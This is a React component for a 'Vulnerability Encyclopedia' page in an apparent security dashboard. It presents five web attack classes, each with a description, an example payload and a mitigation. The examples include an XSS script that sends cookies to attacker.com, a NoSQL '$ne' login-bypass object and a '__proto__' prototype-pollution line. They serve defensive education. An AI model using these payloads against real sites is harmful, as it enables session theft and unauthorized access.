import { useState } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { 
  ShieldAlert, 
  Code2, 
  Database, 
  UserX, 
  FileJson, 
  ExternalLink, 
  X,
  Info
} from 'lucide-react';
import { Card } from '@/components/ui/card';

interface Vulnerability {
  id: string;
  title: string;
  severity: 'Critical' | 'High' | 'Medium';
  icon: React.ElementType;
  description: string;
  example: string;
  mitigation: string;
  color: string;
}

const vulnerabilities: Vulnerability[] = [
  {
    id: 'xss',
    title: 'Cross-Site Scripting (XSS)',
    severity: 'High',
    icon: Code2,
    color: '#00d4c3',
    description: 'Injection of malicious scripts into trusted websites, executing in the victim\'s browser.',
    example: '<script>fetch("https://attacker.com/steal?cookie=" + document.cookie)</script>',
    mitigation: 'Implement strict Content Security Policy (CSP) and sanitize all user inputs.'
  },
  {
    id: 'nosqli',
    title: 'NoSQL Injection',
    severity: 'Critical',
    icon: Database,
    color: '#ff3b30',
    description: 'Exploiting vulnerabilities in NoSQL databases (like MongoDB) to bypass authentication or extract data.',
    example: '{"username": {"$ne": null}, "password": {"$ne": null}}',
    mitigation: 'Use Mongoose schemas and avoid passing raw objects from request body to queries.'
  },
  {
    id: 'auth_bypass',
    title: 'Broken Auth / Bypass',
    severity: 'Critical',
    icon: UserX,
    color: '#ff9500',
    description: 'Failure in authentication mechanisms allowing attackers to impersonate users or gain unauthorized access.',
    example: 'JWT manipulation or insecure direct object references (IDOR).',
    mitigation: 'Use secure session management and implement Multi-Factor Authentication (MFA).'
  },
  {
    id: 'prototype_pollution',
    title: 'Prototype Pollution',
    severity: 'High',
    icon: FileJson,
    color: '#af52de',
    description: 'Modifying the prototype of a JavaScript object, which can lead to RCE or property injection.',
    example: 'Object.assign({}, JSON.parse(\'{"__proto__": {"isAdmin": true}}\'))',
    mitigation: 'Freeze the prototype (Object.freeze) or use Map objects instead of regular objects.'
  },
  {
    id: 'insecure_deserialization',
    title: 'Insecure Deserialization',
    severity: 'High',
    icon: ShieldAlert,
    color: '#5856d6',
    description: 'Flaws where untrusted data is used to abuse the logic of an application or execute remote code.',
    example: 'Passing serialized objects that contain system commands.',
    mitigation: 'Avoid deserializing data from untrusted sources; use simple data formats like JSON.'
  }
];

export default function Encyclopedia() {
  const [selectedThreat, setSelectedThreat] = useState<Vulnerability | null>(null);

  return (
    <div className="space-y-8">
      <div className="flex flex-col gap-2">
        <h1 className="text-3xl font-bold text-[#f4f6fb] flex items-center gap-3">
          <Info className="text-[#00d4c3] w-8 h-8" />
          Vulnerability Encyclopedia
        </h1>
        <p className="text-[#6b7280] max-w-2xl">
          Detailed technical documentation for the primary attack vectors monitored by our AI SIEM system.
        </p>
      </div>

      <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-5">
        {vulnerabilities.map((threat) => (
          <motion.div
            key={threat.id}
            whileHover={{ y: -5 }}
            onClick={() => setSelectedThreat(threat)}
            className="cursor-pointer"
          >
            <Card className="bg-[#111318]/50 backdrop-blur-xl border-white/[0.05] p-6 hover:border-[#00d4c3]/30 transition-all group relative overflow-hidden h-full">
              <div 
                className="absolute top-0 right-0 w-32 h-32 opacity-10 group-hover:opacity-20 transition-opacity"
                style={{ background: `radial-gradient(circle, ${threat.color} 0%, transparent 70%)` }}
              />
              
              <div className="flex justify-between items-start mb-6">
                <div className={`p-3 rounded-xl bg-white/[0.03] border border-white/[0.05] group-hover:border-[#00d4c3]/20 transition-colors`}>
                  <threat.icon className="w-6 h-6" style={{ color: threat.color }} />
                </div>
                <span className={`text-[10px] font-bold uppercase tracking-widest px-2.5 py-1 rounded-full border ${
                  threat.severity === 'Critical' ? 'text-red-500 border-red-500/20 bg-red-500/10' : 
                  'text-orange-500 border-orange-500/20 bg-orange-500/10'
                }`}>
                  {threat.severity}
                </span>
              </div>

              <h3 className="text-lg font-bold text-[#f4f6fb] mb-2 group-hover:text-[#00d4c3] transition-colors">
                {threat.title}
              </h3>
              <p className="text-sm text-[#6b7280] line-clamp-3 leading-relaxed">
                {threat.description}
              </p>
              
              <div className="mt-6 flex items-center gap-2 text-[#00d4c3] text-xs font-bold uppercase tracking-tighter opacity-0 group-hover:opacity-100 transition-opacity">
                Analyze Technical Details <ExternalLink size={12} />
              </div>
            </Card>
          </motion.div>
        ))}
      </div>

      <AnimatePresence>
        {selectedThreat && (
          <div className="fixed inset-0 z-50 flex items-center justify-center p-4">
            <motion.div
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              onClick={() => setSelectedThreat(null)}
              className="absolute inset-0 bg-black/80 backdrop-blur-sm"
            />
            <motion.div
              initial={{ opacity: 0, scale: 0.95, y: 20 }}
              animate={{ opacity: 1, scale: 1, y: 0 }}
              exit={{ opacity: 0, scale: 0.95, y: 20 }}
              className="relative w-full max-w-2xl bg-[#111318] border border-white/[0.1] rounded-3xl overflow-hidden shadow-2xl"
            >
              <div className="h-2 w-full" style={{ backgroundColor: selectedThreat.color }} />
              
              <div className="p-8">
                <div className="flex justify-between items-start mb-6">
                  <div className="flex items-center gap-4">
                    <div className="p-3 rounded-2xl bg-white/[0.03] border border-white/[0.05]">
                      <selectedThreat.icon className="w-8 h-8" style={{ color: selectedThreat.color }} />
                    </div>
                    <div>
                      <h2 className="text-2xl font-bold text-[#f4f6fb]">{selectedThreat.title}</h2>
                      <span className="text-xs text-[#6b7280] font-mono">{selectedThreat.id.toUpperCase()} ATTACK VECTOR</span>
                    </div>
                  </div>
                  <button 
                    onClick={() => setSelectedThreat(null)}
                    className="p-2 rounded-xl hover:bg-white/5 text-[#6b7280] transition-colors"
                  >
                    <X size={20} />
                  </button>
                </div>

                <div className="space-y-6">
                  <section>
                    <h4 className="text-[#00d4c3] text-xs font-bold uppercase tracking-widest mb-2">Technical Overview</h4>
                    <p className="text-[#a6acb8] leading-relaxed">{selectedThreat.description}</p>
                  </section>

                  <section>
                    <h4 className="text-red-400 text-xs font-bold uppercase tracking-widest mb-2">Malicious Example</h4>
                    <div className="bg-[#050505] p-4 rounded-xl border border-white/[0.05] font-mono text-sm text-red-300 overflow-x-auto">
                      <code>{selectedThreat.example}</code>
                    </div>
                  </section>

                  <section>
                    <h4 className="text-green-400 text-xs font-bold uppercase tracking-widest mb-2">SIEM Mitigation Strategy</h4>
                    <div className="bg-green-400/5 p-4 rounded-xl border border-green-400/10 text-green-100/80 text-sm italic">
                      {selectedThreat.mitigation}
                    </div>
                  </section>
                </div>
              </div>
            </motion.div>
          </div>
        )}
      </AnimatePresence>
    </div>
  );
}